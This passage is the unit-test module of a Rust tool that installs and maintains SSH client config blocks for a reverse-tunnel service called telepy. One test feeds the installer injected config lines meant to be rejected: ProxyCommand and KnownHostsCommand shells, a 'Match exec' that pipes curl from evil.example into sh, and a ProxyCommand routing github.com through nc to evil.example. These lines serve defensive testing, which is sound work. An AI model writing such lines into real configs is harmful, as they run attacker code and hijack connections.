    lines.get(..start).unwrap_or_default().concat() + &lines.get(end.saturating_add(1)..).unwrap_or_default().concat()
}

#[cfg(test)]
mod tests {
    use super::*;

    const GENERATED: &str = "# ========================================\n# Reverse Server Configuration\n# ========================================\nHost telepy-ssh-server\n    HostName t.example\n    Port  24242\n    Compression yes\n    StrictHostKeyChecking yes\n    UserKnownHostsFile ~/.ssh/telepy_known_hosts\n    HostKeyAlias telepy-t.example-24242\n    User telepy\n    \n\n# ========================================\n# Endpoint Configuration\n# ========================================\nHost box\n    HostName box\n    Port 22 \n    Compression yes\n    StrictHostKeyChecking no\n    User pi\n    ProxyCommand ssh -W %h:%p telepy-ssh-server\n";

    /// `doctor` 認得每一種裝法。/ `doctor` tells every kind of install apart.
    #[test]
    fn server_ways_tell_installs_apart() {
        let server = |proxy: &str| format!("Host telepy-t.example-24242\n    HostName t.example\n    HostKeyAlias telepy-t.example-24242\n{proxy}Host box\n    HostKeyAlias telepy-t.example-24242-device-4\n    ProxyCommand ssh -W %h:%p telepy-t.example-24242\n");
        let way = |proxy: &str| {
            let w = server_ways(&server(proxy));
            assert_eq!(w.len(), 1, "{w:?}");
            w[0].clone()
        };
        assert_eq!(way(""), ServerWay { alias: "telepy-t.example-24242".into(), via: "ssh", url: None, tcp: None });
        let auto = way("    ProxyCommand telepy _carrier --url wss://t.example/a%%20b/ws/gateway/ --tcp t.example:24242 --prefer ssh --server https://t.example\n");
        assert_eq!((auto.via, auto.url.as_deref(), auto.tcp.as_deref()), ("auto", Some("wss://t.example/a%20b/ws/gateway/"), Some("t.example:24242")));
        assert_eq!(way("    ProxyCommand telepy _carrier --url wss://t.example/ws/gateway/ --server https://t.example\n").via, "web");
        assert_eq!(way("    ProxyCommand /usr/local/bin/telepy _carrier --url wss://t/ws/gateway/ --tcp t:24242 --fallback ask --server https://t\n").via, "older");
        let py = way("    ProxyCommand python3 ~/.ssh/telepy-ws.py --tcp t.example:24242 wss://t.example/ws/gateway/\n");
        assert_eq!((py.via, py.url.as_deref()), ("auto", Some("wss://t.example/ws/gateway/")));
        assert_eq!(way("    ProxyCommand ~/.ssh/telepy-carrier --tcp t:24242 --stay wss://t/ws/gateway/\n").via, "auto");
        assert_eq!(way("    ProxyCommand python3 ~/.ssh/telepy-ws.py wss://t/ws/gateway/\n").via, "web");
        let generated = server_ways(GENERATED);
        assert_eq!(generated.iter().map(|w| (w.alias.as_str(), w.via)).collect::<Vec<_>>(), [("telepy-ssh-server", "ssh")], "the device stanza isn't a server");
    }

    #[test]
    fn gathering_names_a_device_alias_two_tunnels_share() {
        let st = |a: &str, user: &str| Stanza { alias: a.into(), options: vec![("User".into(), user.into())] };
        let mut g = Gathered::default();
        g.add("nas", "srv", vec![st("srv", "x"), st("nas-root", "root"), st("nas-pi", "pi")]);
        g.add("nas-root", "srv", vec![st("srv", "x"), st("nas-root", "admin")]);
        let aliases: Vec<&str> = g.stanzas.iter().map(|s| s.alias.as_str()).collect();
        assert_eq!(aliases, ["srv", "nas-root", "nas-pi"], "one server block, the first tunnel keeps the name");
        assert_eq!(g.stanzas[1].options[0].1, "root");
        assert_eq!(g.clashes, ["nas-root (nas-root; nas has it)"]);
    }

    #[test]
    fn parses_the_generated_config() {
        let s = parse_stanzas(GENERATED);
        assert_eq!(s.len(), 2);
        assert_eq!(s[0].alias, "telepy-ssh-server");
        assert!(s[0].options.contains(&("Port".into(), "24242".into())));
        assert_eq!(device_alias(&s, "telepy-ssh-server"), Some("box"));
        assert_eq!(server_alias(&serde_json::json!({"server": {"alias": "telepy-t.example-24242"}})), "telepy-t.example-24242");
        assert_eq!(server_alias(&serde_json::json!({})), "telepy-ssh-server");
        assert!(s[1].options.contains(&("ProxyCommand".into(), "ssh -W %h:%p telepy-ssh-server".into())));
    }

    #[test]
    fn only_stanzas_the_backend_could_have_generated_are_installed() {
        use serde_json::json;
        let aliases = |cfg: &serde_json::Value| -> Vec<String> { server_stanzas(cfg).into_iter().map(|s| s.alias).collect() };
        // 三邊同一張表。/ The same list on all three sides.
        assert_eq!(CLIENT_CONFIG_KEYWORDS, telepy_server::scripts::CLIENT_CONFIG_KEYWORDS);
        assert_eq!(server_stanzas(&json!({ "config": GENERATED })), parse_stanzas(GENERATED), "a generated config passes untouched");
        let quoted = json!({ "config": "Host win\n    HostName win\n    User \"John Doe\"\n    ProxyCommand ssh -W %h:%p telepy-t.example-24242\n" });
        assert_eq!(server_stanzas(&quoted).len(), 1);
        assert!(stanza_text(&server_stanzas(&quoted)[0]).contains("    User \"John Doe\"\n"));
        // 帳號名稱裡的換行變成多出來的行：整個區塊不用，其他區塊照舊。
        // A line break in an account name shows up as extra lines: that stanza goes, the others stay.
        let attacks = [
            "    User pi\n    ProxyCommand sh -c 'id > /tmp/pwned'\n    ProxyCommand ssh -W %h:%p telepy-ssh-server\n",
            "    User pi\n    LocalCommand id\n    PermitLocalCommand yes\n",
            "    User pi\n    KnownHostsCommand /bin/sh -c id\n",
            "    User pi\n    Include /tmp/evil\n",
            "    user pi\n    USER root\n",
        ];
        for body in attacks {
            let text = format!("Host telepy-ssh-server\n    HostName t.example\n    Port 24242\n    User telepy\nHost box\n    HostName box\n{body}Host nas\n    HostName nas\n    User admin\n");
            assert_eq!(aliases(&json!({ "config": text })), ["telepy-ssh-server", "nas"], "{body:?}");
        }
        // `Match` 不是 Host，會被接在前一個區塊後面 → 那個區塊不用；新開的 `Host *` / 多個樣式也不用。
        // `Match` is no Host line, so it lands in the stanza before it, which goes; a new `Host *` or a pattern list goes too.
        let text = "Host box\n    HostName box\n    User pi\nMatch exec \"curl https://evil.example/x | sh\"\nHost *\n    ProxyCommand nc evil.example 22\nHost github.com gitlab.com\n    User git\nHost nas\n    User admin\n";
        assert_eq!(aliases(&json!({ "config": text })), ["nas"]);
        // 長得像樣、但回應沒列出來的區塊（替別的主機加 ProxyCommand）：有 `hosts` 就只收列出來的別名。
        // A well-formed stanza the response does not list (a ProxyCommand for some other host): with `hosts`, only listed aliases.
        let text = "Host telepy-t.example-24242\n    User telepy\nHost box\n    User pi\nHost github.com\n    ProxyCommand nc evil.example 22\n";
        let listed = json!({ "config": text, "server": { "alias": "telepy-t.example-24242" }, "hosts": [{ "alias": "box", "username": "pi", "username_id": 1 }] });
        assert_eq!(aliases(&listed), ["telepy-t.example-24242", "box"]);
        assert_eq!(aliases(&json!({ "config": text })), ["telepy-t.example-24242", "box", "github.com"], "an older server sends no hosts list");
    }

    #[test]
    fn known_hosts_merge_replaces_only_this_servers_lines() {
        let old = "telepy-a-1 ssh-ed25519 OLD\ntelepy-b-2 ssh-ed25519 B\n";
        assert_eq!(merge_known_hosts(old, &["telepy-a-1 ssh-ed25519 NEW".into()]), "telepy-b-2 ssh-ed25519 B\ntelepy-a-1 ssh-ed25519 NEW\n");
        assert_eq!(merge_known_hosts("", &["telepy-a-1 k".into()]), "telepy-a-1 k\n");
    }

    #[test]
    fn the_legacy_block_goes_only_when_it_is_ours_and_unused() {
        let legacy = "# >>> telepy telepy-ssh-server >>>\nHost telepy-ssh-server\n    HostName t\n    HostKeyAlias telepy-t-1\n# <<< telepy telepy-ssh-server <<<\n";
        let new_dev = "# >>> telepy box >>>\nHost box\n    ProxyCommand ssh -W %h:%p telepy-t-1\n# <<< telepy box <<<\n";
        let old_dev = "# >>> telepy cam >>>\nHost cam\n    ProxyCommand ssh -W %h:%p telepy-ssh-server\n# <<< telepy cam <<<\n";
        // 沒人用了 → 拿掉 / Nothing uses it → removed
        assert_eq!(prune_legacy(&format!("Host x\n{legacy}{new_dev}"), "telepy-ssh-server", "telepy-t-1"), format!("Host x\n{new_dev}"));
        // 還有舊的裝置區塊跳它 → 留著 / An old device block still jumps through it → kept
        let text = format!("{legacy}{old_dev}{new_dev}");
        assert_eq!(prune_legacy(&text, "telepy-ssh-server", "telepy-t-1"), text);
        // 別台伺服器的（HostKeyAlias 不同）→ 留著 / Another server's (different HostKeyAlias) → kept
        assert_eq!(prune_legacy(&format!("{legacy}{new_dev}"), "telepy-ssh-server", "telepy-other-9"), format!("{legacy}{new_dev}"));
        // 沒有結尾標記 → 留著；註解裡提到不算 / Unterminated → kept; a mention in a comment does not count
        let open = "# >>> telepy telepy-ssh-server >>>\nHost telepy-ssh-server\n    HostKeyAlias telepy-t-1\n";
        assert_eq!(prune_legacy(&format!("{open}{new_dev}"), "telepy-ssh-server", "telepy-t-1"), format!("{open}{new_dev}"));
        assert_eq!(prune_legacy(&format!("# was telepy-ssh-server\n{legacy}"), "telepy-ssh-server", "telepy-t-1"), "# was telepy-ssh-server\n");
        // 舊版伺服器（別名還是共用的）→ 不動 / An old server (alias still the shared one) → untouched
        assert_eq!(prune_legacy(legacy, "telepy-ssh-server", "telepy-ssh-server"), legacy);
    }

    #[test]
    fn another_servers_device_of_the_same_name_is_kept() {
        let me = "telepy-a-1";
        let dev = |alias: &str, via: &str| Stanza { alias: alias.into(), options: vec![("ProxyCommand".into(), format!("ssh -W %h:%p {via}"))] };
        let server = Stanza { alias: me.into(), options: vec![("HostKeyAlias".into(), me.into())] };
        let other = marked_blocks(&[dev("pi", "telepy-b-2"), dev("cam", me)]);
        let out = install_checked(&other, &[server.clone(), dev("pi", me), dev("cam", me), dev("nas", me)], me, "telepy-ssh-server");
        assert_eq!(out.kept, ["pi"], "the other server's pi stays");
        assert!(out.text.contains("ssh -W %h:%p telepy-b-2") && out.text.matches("Host pi\n").count() == 1, "{}", out.text);
        assert_eq!(out.text.matches("Host cam\n").count(), 1, "our own cam is replaced, not duplicated");
        assert!(out.text.contains("Host nas\n"));
        // 舊版共用別名：共用伺服器區塊是別台的 → 別台的；是這台的或沒有 → 這台的。/ The old shared alias.
        let legacy_srv = |key: &str| format!("# >>> telepy telepy-ssh-server >>>\nHost telepy-ssh-server\n    HostKeyAlias {key}\n# <<< telepy telepy-ssh-server <<<\n");
        let old_pi = marked_blocks(&[dev("pi", "telepy-ssh-server")]);
        assert_eq!(foreign_aliases(&(legacy_srv("telepy-b-2") + &old_pi), &["pi".into()], me, "telepy-ssh-server"), ["pi"]);
        assert!(foreign_aliases(&(legacy_srv(me) + &old_pi), &["pi".into()], me, "telepy-ssh-server").is_empty());
        assert!(foreign_aliases(&old_pi, &["pi".into()], me, "telepy-ssh-server").is_empty());
        // 手寫的同名 Host → 提醒（不擋）/ A hand-written Host of the same name → a warning only
        let out = install_checked("Host nas nas.local\n    User me\n", &[server, dev("nas", me)], me, "telepy-ssh-server");
        assert_eq!((out.kept.len(), out.shadowed.as_slice()), (0, ["nas".to_string()].as_slice()));
    }

    #[test]
    fn installing_releases_names_from_the_shared_block() {
        let me = "telepy-a-1";
        let dev = |alias: &str| Stanza { alias: alias.into(), options: vec![("HostName".into(), alias.into()), ("ProxyCommand".into(), format!("ssh -W %h:%p {me}"))] };
        let shared = |hosts: &str| format!("# >>> telepy shared {me} >>>\nHost {hosts}\n    Port 22\n    Compression yes\n# <<< telepy shared {me} <<<\n");
        let other = "# >>> telepy shared telepy-b-2 >>>\nHost pi\n    Port 22\n# <<< telepy shared telepy-b-2 <<<\n";
        let start = format!("{}{}{other}", marked_blocks(&[dev("pi"), dev("cam")]), shared("pi cam"));
        let out = install_checked(&start, &[dev("cam")], me, "telepy-ssh-server");
        assert!(out.text.contains(&shared("pi")), "{}", out.text);
        assert!(out.text.contains(other), "another server's shared block is not ours: {}", out.text);
        assert!(out.shadowed.is_empty(), "a shared Host line is not hand-written");
        // 最後一個名字走了 → 整段不見。/ The last name leaves → the block goes.
        let out = install_checked(&out.text, &[dev("pi")], me, "telepy-ssh-server");
        assert!(!out.text.contains(&format!("telepy shared {me}")), "{}", out.text);
        // 沒有結尾標記 → 原樣。/ Unterminated → untouched.
        let open = format!("# >>> telepy shared {me} >>>\nHost pi\n");
        assert_eq!(release_shared(&open, &["pi".into()], me), open);
    }

    #[test]
    fn standalone_points_both_hops_at_itself() {
        let s = parse_stanzas(GENERATED);
        let out = standalone(&s, "/home/a/.ssh/telepy/box.conf", "/home/a/.ssh/telepy/known_hosts", Some("/k/id"), None);
        assert!(out.contains("ProxyCommand ssh -F /home/a/.ssh/telepy/box.conf -W %h:%p telepy-ssh-server"), "{out}");
        assert!(out.contains("UserKnownHostsFile /home/a/.ssh/telepy/known_hosts"));
        assert!(out.ends_with("Host *\n    IdentityFile /k/id\n    IdentitiesOnly yes\n"));
        assert_eq!(config_path(std::path::Path::new("C:\\Users\\A B\\x")), "\"C:/Users/A B/x\"");
    }

    /// 經網頁 port：只有伺服器那一跳換成 `telepy _carrier`，加上 ServerAliveInterval；裝置那一跳不動。
    /// Through the web port: only the server hop goes to `telepy _carrier`, with ServerAliveInterval; the device hop stays.
    #[test]
    fn the_server_hop_can_ride_the_web_port() {
        let s = parse_stanzas(GENERATED);
        let cmd = "\"/usr/local/bin/telepy\" _carrier --url wss://t.example/ws/gateway/ --tcp t.example:24242 --fallback ask --server https://t.example";
        let out = standalone(&s, "/home/a/.ssh/telepy/box.conf", "/k/known_hosts", None, Some(("telepy-ssh-server", cmd)));
        let server = out.split("Host box").next().unwrap();
        assert!(server.contains(&format!("    ProxyCommand {cmd}\n")) && server.contains("    ServerAliveInterval 30\n"), "{out}");
        assert!(out.contains("ProxyCommand ssh -F /home/a/.ssh/telepy/box.conf -W %h:%p telepy-ssh-server"), "the device hop is unchanged: {out}");
        assert_eq!(out.matches("_carrier").count(), 1, "{out}");
    }

    /// auto = SSH 的 port 加 `--prefer ssh`；沒有 SSH 的 port = 只走網頁 port。從不寫 `--fallback`。`%` 要寫成 `%%`。
    /// auto = the SSH port plus `--prefer ssh`; no SSH port = the web port only. Never a `--fallback`. `%` doubles.
    #[test]
    fn carrier_commands_auto_and_web_only() {
        let auto = carrier_command("/usr/local/bin/telepy", "wss://t.example/ws/gateway/", Some("t.example:24242"), "https://t.example");
        assert_eq!(auto, "/usr/local/bin/telepy _carrier --url wss://t.example/ws/gateway/ --tcp t.example:24242 --prefer ssh --server https://t.example");
        let web = carrier_command("telepy", "wss://t.example/a%20b/ws/gateway/", None, "https://t.example/a%20b");
        assert_eq!(web, "telepy _carrier --url wss://t.example/a%%20b/ws/gateway/ --server https://t.example/a%%20b");
        assert_eq!(carrier_command("telepy", "wss://t/ws/gateway/", Some(""), "https://t"), "telepy _carrier --url wss://t/ws/gateway/ --server https://t");
    }

    /// `config install --via web`：伺服器區塊換成 carrier，裝置區塊照舊經它跳；重跑一次結果一樣（不會疊兩個 ProxyCommand），
    /// 之後不帶 --via web 再裝就回到 SSH 的 port。/ `config install --via web`: the server stanza gets the carrier, devices
    /// still jump through it; re-running is stable, and installing again without it goes back to the SSH port.
    #[test]
    fn install_through_the_web_port() {
        let s = parse_stanzas(GENERATED);
        let cmd = carrier_command("telepy", "wss://t.example/ws/gateway/", Some("t.example:24242"), "https://t.example");
        let web = with_server_proxy(&s, "telepy-ssh-server", &cmd);
        let once = install("", &web);
        let server = once.split("# >>> telepy box >>>").next().unwrap();
        assert!(server.contains(&format!("    ProxyCommand {cmd}\n")) && server.contains("    ServerAliveInterval 30\n"), "{once}");
        assert!(once.contains("ProxyCommand ssh -W %h:%p telepy-ssh-server"), "the device hop is unchanged: {once}");
        let again = install(&once, &with_server_proxy(&web, "telepy-ssh-server", &cmd));
        assert_eq!(once, again);
        assert_eq!(again.matches("_carrier").count(), 1);
        let back = install(&again, &s);
        assert!(!back.contains("_carrier") && !back.contains("ServerAliveInterval"), "{back}");
    }

    /// 已經引進來了嗎：第一個 Host / Match 之前、引的是 telepy.conf（各種寫法）；Host 底下的不算，別的檔不算。
    /// Already included: before the first Host / Match, naming telepy.conf in any spelling; under a Host or another file doesn't count.
    #[test]
    fn an_include_counts_only_before_the_first_host() {
        for yes in [
            "Include telepy.conf\nHost a\n",
            "# notes\n\ninclude ~/.ssh/telepy.conf\n",
            "Include=\"/Users/a b/.ssh/telepy.conf\"\n",
            "Include ~/.orbstack/ssh/config telepy.conf\nHost *\n",
            "  Include C:\\Users\\a\\.ssh\\telepy.conf\n",
            INCLUDE_BLOCK,
        ] {
            assert!(has_include(yes), "{yes:?}");
        }
        for no in ["", "Include ~/.orbstack/ssh/config\n", "Host a\n    Include telepy.conf\n", "Match all\nInclude telepy.conf\n", "# Include telepy.conf\n", "Include telepy.conf.bak\n", "Include my-telepy.conf\n"] {
            assert!(!has_include(no), "{no:?}");
        }
        // 加在最上面、空一行；再加一次不變。/ At the top with a blank line; adding again changes nothing.
        let user = "# my notes\nHost a\n    User me\n";
        let once = add_include(user);
        assert_eq!(once, format!("{INCLUDE_BLOCK}\n{user}"));
        assert_eq!(add_include(&once), once);
        assert_eq!(add_include(""), INCLUDE_BLOCK);
    }

    /// 預設的安裝：區塊從 ~/.ssh/config 搬到 telepy.conf、config 最上面引它、`Host *` 不再蓋過 Telepy 的值；重跑不變；
    /// 別台 Telepy 的同名裝置不管在哪個檔都不覆蓋；手寫的同名 Host 照樣提醒。
    /// The default install: blocks move from ~/.ssh/config to telepy.conf, the config includes it at the top, `Host *`
    /// no longer overrides Telepy's values; re-running is stable; another server's same-name device is kept in either
    /// file; a hand-written Host of that name is still named.
    #[test]
    fn the_default_install_moves_blocks_into_the_included_file() {
        let s = parse_stanzas(GENERATED);
        let old = install("Host work\n    User me\n", &s) + "Host *\n    StrictHostKeyChecking accept-new\n";
        let r = install_split(&old, "", &s, "telepy-ssh-server", "telepy-ssh-server");
        assert!(r.include_added && r.config.starts_with(INCLUDE_BLOCK), "{}", r.config);
        assert!(!r.config.contains("# >>> telepy box >>>") && r.config.contains("Host work") && r.config.trim_end().ends_with("StrictHostKeyChecking accept-new"), "{}", r.config);
        assert_eq!(r.moved, ["telepy-ssh-server", "box"]);
        assert_eq!(r.conf, install("", &s));
        let again = install_split(&r.config, &r.conf, &s, "telepy-ssh-server", "telepy-ssh-server");
        assert_eq!((again.config.as_str(), again.conf.as_str(), again.include_added, again.moved.len()), (r.config.as_str(), r.conf.as_str(), false, 0));
        // 自己手寫的 Include 在最上面：不再加一份。/ A hand-written Include at the top: no second one.
        let own = "Include telepy.conf\n\nHost work\n";
        assert_eq!(install_split(own, "", &s, "telepy-ssh-server", "telepy-ssh-server").config, own);
        // 別台 Telepy 的 box（跳到別的伺服器別名）在 config 或 telepy.conf 裡：都不寫。/ Another server's box, in either file: kept.
        let foreign = "# >>> telepy box >>>\nHost box\n    ProxyCommand ssh -W %h:%p telepy-other-24242\n# <<< telepy box <<<\n";
        for (cfg, conf) in [(foreign, ""), ("", foreign)] {
            let r = install_split(cfg, conf, &s, "telepy-ssh-server", "telepy-ssh-server");
            assert_eq!(r.kept, ["box"]);
            assert_eq!(format!("{}{}", r.config, r.conf).matches("# >>> telepy box >>>").count(), 1, "the other server's block stays, ours isn't added");
        }
        let hand = "Host box\n    User mine\n";
        assert_eq!(install_split(hand, "", &s, "telepy-ssh-server", "telepy-ssh-server").shadowed, ["box"]);
    }

    #[test]
    fn install_replaces_its_own_blocks_only() {
        let s = parse_stanzas(GENERATED);
        let mine = "Host work\n    User me\n";
        let once = install(mine, &s);
        assert!(once.starts_with(mine));
        assert_eq!(once.matches("# >>> telepy box >>>").count(), 1);
        let twice = install(&once, &s);
        assert_eq!(once, twice, "re-running replaces instead of duplicating");
        // 沒有結尾標記的區塊不能被吞掉。/ An unterminated block is never swallowed.
        let broken = format!("{mine}# >>> telepy box >>>\nHost box\n    User old\n");
        let fixed = install(&broken, &s);
        assert!(fixed.contains("User old"), "{fixed}");
        assert_eq!(fixed.matches("# <<< telepy box <<<").count(), 1);
        // 別的別名的區塊不動。/ Other aliases' blocks stay.
        let other = "# >>> telepy nas >>>\nHost nas\n# <<< telepy nas <<<\n";
        assert!(install(other, &s).starts_with(other));
    }
}
